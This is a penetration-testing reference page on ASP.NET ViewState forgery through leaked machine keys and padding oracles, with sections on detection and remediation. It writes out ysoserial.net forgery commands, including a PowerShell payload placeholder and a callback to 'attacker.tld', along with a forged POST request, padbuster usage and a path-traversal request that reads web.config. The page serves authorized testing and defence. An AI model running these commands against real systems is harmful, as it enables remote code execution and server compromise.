# ASP.NET ViewState Attacks

ASP.NET ViewState is a Base64-encoded, `LosFormatter`-serialized blob (`__VIEWSTATE`) that Web Forms uses to persist page and control state across postbacks — and when its `machineKey` leaks or its integrity check is disabled, an attacker can serialize a .NET gadget chain into it and turn a hidden form field into remote code execution.

> [!warning] Authorized use only
> Forging ViewState against an application you are not explicitly authorized to test executes code on the target's IIS worker process — it is unambiguous remote code execution and, in most jurisdictions, a computer-misuse offence without written permission. Machine-key disclosure is real: Microsoft reported in February 2025 that it had identified **over 3,000 publicly disclosed keys** being copied into production sites. Confirm scope in writing, prove the key controls the target with a benign `--dryrun` or a non-destructive command first, and clean up any web shell you drop.

---

## Overview

ViewState is serialized with `LosFormatter` — a thin wrapper around .NET's `ObjectStateFormatter` — which is the same insecure-deserialization primitive family covered in [[Insecure-Deserialization-Chains]]. Two configuration settings, both on the `<machineKey>` element in `web.config` (or `machine.config`), gate its security:

- **MAC / integrity (`validationKey` + `validationAlg`)** — ASP.NET appends an HMAC over the serialized blob, keyed by the site's `validationKey`. Tampering is detected *before* deserialization runs, so a forged gadget chain is rejected at the MAC check. This is controlled per-page by `EnableViewStateMac`; per Microsoft's own documentation it **defaults to `true`** and "should never be set to `false` in a production Web site, even if the application or page does not use view state."
- **Encryption (`decryptionKey` + `decryptionAlg`)** — optional AES/DES/3DES encryption layered on top of the MAC-protected blob, controlled by `viewStateEncryptionMode`.

The security of the whole scheme reduces to the secrecy of the `machineKey`. There are three ways in:

1. **`machineKey` disclosure → direct forgery.** If `validationKey` (and `decryptionKey`, if encryption is on) leak — via an exposed `web.config`, a source-code leak, a default/sample key copied from documentation, or a match against a public known-key list — an attacker computes a valid MAC over their own malicious ViewState. No oracle needed; the server accepts the forged blob and deserializes the gadget chain. **This is the dominant real-world path** (the December 2024 Godzilla campaign Microsoft documented used exactly this).
2. **MAC disabled → free tampering.** If `EnableViewStateMac` is somehow off (a legacy override, or the historical pre-patch bug that let MAC checking be bypassed per request), the blob can be modified at will — and if it is also encrypted, it becomes a CBC [[Crypto-and-Configuration/Cryptographic-Flaws/Padding-Oracle-Attacks|padding-oracle]] target.
3. **Padding oracle → decrypt and forge.** When encryption is on but decryption errors are distinguishable (the classic **CVE-2010-3332**, "ASP.NET Padding Oracle Vulnerability"), the CBC padding oracle recovers keystream to decrypt and forge ViewState without ever knowing the key.

The catastrophic outcome in every case is the same: a `LosFormatter`-serialized **gadget chain** (e.g. `TypeConfuseDelegate`, `TextFormattingRunProperties`, `ActivitySurrogateSelector`) deserialized by the ASP.NET runtime, yielding RCE as the IIS application-pool identity.

### Anatomy of a `__VIEWSTATE` field

A Web Forms page delivers three related hidden fields:

```html
<input type="hidden" name="__VIEWSTATE"
       value="/wEPDwUKLTk2Njk3OTQxNg9kF... (Base64) ...=" />
<input type="hidden" name="__VIEWSTATEGENERATOR" value="CA0B0334" />
<input type="hidden" name="__EVENTVALIDATION"
       value="/wEdAAY... " />
```

- **`__VIEWSTATE`** — the Base64 `LosFormatter` blob itself. If it is *not* encrypted, Base64-decoding it reveals the serialized object graph, beginning with the `LosFormatter` marker bytes `FF 01`.
- **`__VIEWSTATEGENERATOR`** — a hex value derived from the page's type and `TemplateSourceDirectory`. **You need this to forge a valid MAC**, because it feeds into the "purpose string" (`ViewStateUserKey`/generator) that ASP.NET mixes into the HMAC. It is right there in the page — copy it verbatim.
- **`__EVENTVALIDATION`** — a separate MAC-protected field; not the RCE vector but worth noting because it is keyed the same way.

If `__VIEWSTATEGENERATOR` is present but `__VIEWSTATE` is short/absent, the page may have ViewState disabled at the page level — the generator value is still useful for probing.

---

## How It Works

The MAC that protects `__VIEWSTATE` is, in modern ASP.NET (4.5+), computed over the serialized bytes concatenated with a **purpose string** that includes the `__VIEWSTATEGENERATOR` value and, if set, `ViewStateUserKey`. To forge a blob an attacker must reproduce that exact input:

```text
HMAC = MAC( LosFormatter(gadget_chain) || purpose(generator, [userkey]) , validationKey )
```

That is why a forgery needs three things off the page — which are all public — plus the key, which is not:

| Ingredient | Source | Public? |
|---|---|---|
| Serialized gadget chain | Generated by ysoserial.net | n/a |
| `__VIEWSTATEGENERATOR` | Hidden field on the page | Yes |
| `validationAlg` / `decryptionAlg` | Often default (`HMACSHA256` / `AES`); legacy uses `SHA1`/`AES` | Inferable |
| `validationKey` (+ `decryptionKey` if encrypted) | `web.config` / known-key list / default key | **No — this is the whole game** |

Legacy applications (.NET 4.0 and below, or apps with `compatibilityMode` not set to Framework45) use a different MAC construction — ysoserial.net's `--islegacy` switch selects it, and `--apppath`/`--path` simulate the `TemplateSourceDirectory` the legacy purpose string needs.

---

## Finding It

Look for the Web Forms fingerprint and then assess how ViewState is protected.

```bash
# Fingerprint Web Forms: .aspx extension, __VIEWSTATE / __VIEWSTATEGENERATOR fields,
# and the X-AspNet-Version / X-Powered-By headers
curl -s https://target/Default.aspx | grep -oE '__VIEWSTATE(GENERATOR)?" value="[^"]*"'
curl -sI https://target/Default.aspx | grep -iE 'x-aspnet-version|x-powered-by|server'
```

```bash
# Decode a captured __VIEWSTATE blob. If it decodes to readable serialized markers
# (starts FF 01), it is NOT encrypted — only MAC-protected (or unprotected).
echo "/wEPDwUKLTk2Njk3OTQxNg9kFgIC... " | base64 -d 2>/dev/null | xxd | head
# 00000000: ff01 ...   <- LosFormatter marker: plaintext, integrity-only
# High-entropy bytes with no FF01 marker  <- encrypted (viewStateEncryptionMode on)
```

Decision points:

- **Decodes cleanly, no MAC in evidence** → test for MAC-off tampering.
- **Decodes cleanly, MAC present** → you need `validationKey`. Hunt for `web.config` disclosure, LFI, source leak, or a known-key match.
- **High-entropy blob (encrypted)** → you need both keys, or a padding oracle (CVE-2010-3332 class).

Hunting the key itself is the real work:

```bash
# Directory/file exposure that leaks web.config or a backup of it
ffuf -w wordlist.txt -u https://target/FUZZ -mc 200 \
  -w <(printf 'web.config\nweb.config.bak\nweb.config.old\nweb_backup.config\n')
# LFI / path traversal reading the key straight out of web.config
curl -s "https://target/download.aspx?file=..\\..\\web.config"
```

`badsecrets` (Python) checks a captured `__VIEWSTATE` against its bundled list of leaked/default machine keys and is the fastest first pass once you have a blob — note the tool is **not installed here** (`command -v badsecrets` → nothing); install from the project (`pip install badsecrets`) and cite its README for the current CLI.

---

## Exploitation

`ysoserial.net` (the .NET fork, `ysoserial.exe`, run under Mono on Linux) has a dedicated **ViewState plugin** whose description is exactly "Generates a ViewState using known MachineKey parameters." `padbuster` **is** installed here (`/usr/bin/padbuster`) for the oracle variant; `ysoserial.exe` is not on this box — obtain it from the project releases.

### Path 1 — machineKey disclosure (no oracle)

Once you hold the key, forging is a single ysoserial.net invocation. The generator value comes off the page; the algorithms match the target's `<machineKey>`.

```bash
# Modern (4.5+) MAC-only target — you recovered validationKey + validationAlg
mono ysoserial.exe -p ViewState \
  -g TextFormattingRunProperties \
  -c "powershell -e <base64-encoded-payload>" \
  --generator="CA0B0334" \
  --validationalg="HMACSHA256" \
  --validationkey="A0B1C2...deadbeef" \
  --path="/Default.aspx" --apppath="/"
```

```bash
# Target that also ENCRYPTS ViewState — supply the decryption key + algorithm too
mono ysoserial.exe -p ViewState \
  -g TypeConfuseDelegate \
  -c "cmd /c ping attacker.tld" \
  --generator="CA0B0334" \
  --validationalg="SHA1"  --validationkey="<VALIDATION_KEY>" \
  --decryptionalg="AES"   --decryptionkey="<DECRYPTION_KEY>" \
  --islegacy
```

Key flags of the ViewState plugin (from the ysoserial.net README):

| Flag | Meaning |
|---|---|
| `-p ViewState` | Select the ViewState plugin |
| `-g, --gadget` | Gadget chain (default `ActivitySurrogateSelector`); `TextFormattingRunProperties`, `TypeConfuseDelegate` common for ViewState |
| `-c, --command` | Command for the gadget; `--rawcmd` runs it without a `cmd /c` prefix |
| `--vsg, --generator` | The `__VIEWSTATEGENERATOR` value (hex) — from the page |
| `--va, --validationalg` / `--vk, --validationkey` | Validation algorithm / key (`SHA1`, `HMACSHA256/384/512`, `MD5`; default `HMACSHA256`) |
| `--da, --decryptionalg` / `--dk, --decryptionkey` | Encryption algorithm / key (`DES`, `3DES`, `AES`; default `AES`) — only if ViewState is encrypted |
| `--path` / `--apppath` | Target page and application path (`TemplateSourceDirectory` simulation) |
| `--islegacy` | Legacy MAC algorithm for .NET 4.0 and below |
| `--vsuk, --viewstateuserkey` | Set `ViewStateUserKey` if the app configures one |
| `--dryrun` | Produce a valid ViewState **without** the exploit payload — use this to prove the key is correct non-destructively |

Deliver the forged blob by POSTing it back as `__VIEWSTATE` on the next request, URL-encoded, alongside the unchanged `__VIEWSTATEGENERATOR`:

```http
POST /Default.aspx HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 2187

__VIEWSTATE=%2FwEP...forged...%3D%3D&__VIEWSTATEGENERATOR=CA0B0334&__EVENTVALIDATION=%2FwEd...
```

> [!tip] Prove the key before you fire a payload
> Run the same command with `--dryrun` first and submit the resulting blob. A page that renders normally (HTTP 200, no `ViewStateException`) confirms the MAC validated — i.e. the key is correct — **without** executing anything. Only then swap in the real gadget and command.

### Path 2 — padding oracle (CVE-2010-3332)

When ViewState is encrypted and decryption errors are distinguishable in the response or timing, a CBC padding oracle recovers/forges plaintext without the key. This is the same mechanism as any CBC oracle — see [[Crypto-and-Configuration/Cryptographic-Flaws/Padding-Oracle-Attacks|Padding Oracle Attacks]] and Block-Cipher-Modes for the underlying attack; the recovered/forged plaintext is a `LosFormatter` gadget chain.

```bash
# Block size must match the cipher: 8 for legacy 3DES, 16 for AES (modern default);
# it must match the target's decryptionAlg.
padbuster "https://target/page.aspx" "<url-decoded __VIEWSTATE>" 8 -encoding 3
```

### CVEs worth citing

Both verified against NVD:

- **CVE-2010-3332** — *ASP.NET Padding Oracle Vulnerability.* .NET Framework (1.1 SP1 through 4.0) as used for ASP.NET in IIS "provides detailed error codes during decryption attempts, which allows remote attackers to decrypt and modify encrypted View State … via a padding oracle attack." Published 2010-09-22; CVSS v2 base **6.4** (`AV:N/AC:L/Au:N/C:P/I:P/A:N`).
- **CVE-2020-0688** — *Microsoft Exchange Memory Corruption / static machineKey.* A remote code execution vulnerability in Microsoft Exchange because installations shipped a **static, shared `validationKey`/`decryptionKey`**, letting any authenticated user forge a `__VIEWSTATE` payload against the Exchange Control Panel and reach RCE. Published 2020-02-11; CVSS v3.1 base **8.8** (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`). The canonical demonstration of "known key → ViewState RCE" and still widely exploited.

---

## Impact

| Factor | Detail |
|---|---|
| Primary impact | Remote code execution as the IIS application-pool identity |
| Preconditions | A leaked/known/default `machineKey`, or MAC disabled, or a distinguishable padding oracle on an encrypted blob |
| Access required | Usually **unauthenticated** (any request that echoes `__VIEWSTATE`); CVE-2020-0688 needs a single authenticated mailbox user |
| Blast radius | Full compromise of the web application and, absent isolation, the underlying host; lateral movement from there |
| Persistence | Attackers commonly drop a web shell (e.g. Godzilla) after the first RCE |
| Detectability | Moderate–high — repeated malformed postbacks and `ViewStateException` bursts are visible if logged |

---

## Detection

Defender-side signals for a targeted ASP.NET estate:

- **`ViewStateException` / `MacException` bursts** in the application event log or ELMAH — a spike of view-state validation failures against one page is a forgery or padding-oracle sweep, not normal traffic. A padding oracle in particular generates *thousands* of failed decryptions to recover a single block.
- **Repeated malformed `__VIEWSTATE` postbacks**, especially with an unchanged `__VIEWSTATEGENERATOR` but a wildly different-length `__VIEWSTATE`, or POSTs to `.aspx` pages that do not normally take a ViewState postback.
- **WAF / IDS signatures** for known ysoserial.net gadget markers — `TypeConfuseDelegate`, `TextFormattingRunProperties`, `ActivitySurrogateSelector`, and the `System.Windows.Data.ObjectDataProvider` / `Microsoft.PowerShell.Editor` type strings these chains embed.
- **Post-exploitation follow-through**: `w3wp.exe` spawning `cmd.exe`, `powershell.exe`, or writing `.aspx`/`.ashx` files into the web root is the tell that a forged ViewState already succeeded. Alert on child processes of the IIS worker.
- **Inventory the machine keys.** Microsoft published a detection script alongside its February 2025 advisory to check whether a site is using one of the 3,000+ publicly disclosed keys — run it across the estate.

---

## Remediation

- **Never disable `EnableViewStateMac`.** Per Microsoft it defaults to `true` and must stay `true` on every page in production — the MAC protects other ASP.NET functions beyond view state, and there is no legitimate reason to turn it off. Ensure no legacy per-request override path remains reachable.
- **Use a unique, cryptographically random `machineKey` per application.** Never ship a default or sample key; never copy one from documentation, a blog, or a public repository. Generate with `<machineKey>` auto-generation or a proper RNG, and store `web.config` outside any web-servable path.
- **Rotate immediately on any suspicion of disclosure** — a `web.config` leak, a source-code leak, or a match against a known-key list means the key is burned; regenerate `validationKey` and `decryptionKey` and redeploy.
- **Patch.** CVE-2010-3332 is fixed by MS10-070; CVE-2020-0688 by the February 2020 Exchange cumulative update (which makes Exchange generate a unique key per install). Keep the .NET Framework and Exchange fully patched.
- **Encrypt as well as MAC** (`viewStateEncryptionMode="Always"`) so a blob cannot be inspected or oracle-attacked in the clear — but treat this as defence in depth, not a substitute for key secrecy.
- **Set `ViewStateUserKey`** (e.g. to the session ID) in `Page.OnInit` — it mixes a per-user secret into the MAC purpose string, which both hardens forgery and provides ViewState-level CSRF protection.
- **Return generic errors** for all ViewState validation failures; do not distinguish "bad MAC" from "bad padding" in responses or timing, which is the precondition for the padding-oracle variant.
- **Migrate off Web Forms / `LosFormatter`** where feasible, toward stateless, explicitly signed tokens and frameworks that do not deserialize attacker-reachable object graphs.

---

## References

- [CVE-2010-3332 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2010-3332) — ASP.NET Padding Oracle Vulnerability (verified: published 2010-09-22, CVSS v2 6.4).
- [CVE-2020-0688 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2020-0688) — Exchange static machineKey ViewState RCE (verified: published 2020-02-11, CVSS v3.1 8.8).
- [Page.EnableViewStateMac Property — Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.web.ui.page.enableviewstatemac) — default `true`; "should never be set to `false` in a production Web site."
- [Code injection attacks using publicly disclosed ASP.NET machine keys — Microsoft Threat Intelligence, 6 February 2025](https://www.microsoft.com/en-us/security/blog/2025/02/06/code-injection-attacks-using-publicly-disclosed-asp-net-machine-keys/) — 3,000+ publicly disclosed keys; Godzilla campaign.
- [ysoserial.net — README, ViewState plugin](https://github.com/pwntester/ysoserial.net) — plugin description and full flag reference.
- [badsecrets](https://github.com/blacklanternsecurity/badsecrets) — known/default machine-key detection from a captured `__VIEWSTATE` (not installed here).
- Soroush Dalili & others — *Deep dive into the security of ASP.NET ViewState* (ysoserial.net wiki / NCC Group) — MAC/purpose-string construction detail.

---

## Related

- [[Insecure-Deserialization-Chains]] — the `LosFormatter`/`ObjectStateFormatter` gadget-chain family ViewState deserializes.
- [[ysoserial]] — the JVM sibling tool; ysoserial.net's ViewState plugin is the .NET analogue.
- [[Crypto-and-Configuration/Cryptographic-Flaws/Padding-Oracle-Attacks|Padding Oracle Attacks]] — the CBC oracle behind the CVE-2010-3332 forgery path.
- Block-Cipher-Modes — why CBC padding leaks enable ViewState decryption and forgery.
- HMAC-and-Message-Authentication — the MAC construction that a leaked `validationKey` defeats.
- [[Misconfiguration-Vulnerabilities]] — exposed `web.config` and default keys as the enabling misconfiguration.
